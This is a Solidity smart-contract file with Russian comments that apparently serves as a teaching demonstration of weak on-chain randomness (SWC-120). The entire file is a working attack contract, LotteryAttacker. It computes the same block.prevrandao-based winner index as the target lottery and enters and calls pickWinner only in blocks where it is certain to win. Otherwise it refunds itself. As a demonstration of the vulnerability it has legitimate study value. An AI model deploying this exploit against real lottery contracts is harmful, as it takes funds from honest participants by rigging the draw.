// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface ILottery {
    function enter() external payable;

    function pickWinner() external;
}

/// @title Демонстрация атаки на Lottery из ТЗ №12
/// @notice Контракт заранее вычисляет тот же индекс, что и pickWinner(),
///         и входит в лотерею только тогда, когда гарантированно выигрывает.
/// @dev Учебный пример уязвимости SWC-120 (Weak Sources of Randomness).
contract LotteryAttacker {
    ILottery public immutable lottery;
    address public immutable owner;

    constructor(address _lottery) {
        lottery = ILottery(_lottery);
        owner = msg.sender;
    }

    /// @param playersBefore число участников, уже вошедших в лотерею
    /// @return attacked была ли проведена атака в этом блоке
    function attack(uint256 playersBefore) external payable returns (bool attacked) {
        require(msg.sender == owner, "Only owner");
        require(msg.value == 0.01 ether, "Need ticket price");
        // Наш индекс в массиве players будет равен playersBefore.
        if (uint256(block.prevrandao) % (playersBefore + 1) == playersBefore) {
            lottery.enter{value: msg.value}();
            lottery.pickWinner();
            attacked = true;
        } else {
            // В этом блоке мы бы проиграли — возвращаем деньги и ждём следующий блок.
            payable(owner).transfer(msg.value);
        }
    }

    function withdraw() external {
        require(msg.sender == owner, "Only owner");
        payable(owner).transfer(address(this).balance);
    }

    receive() external payable {}
}
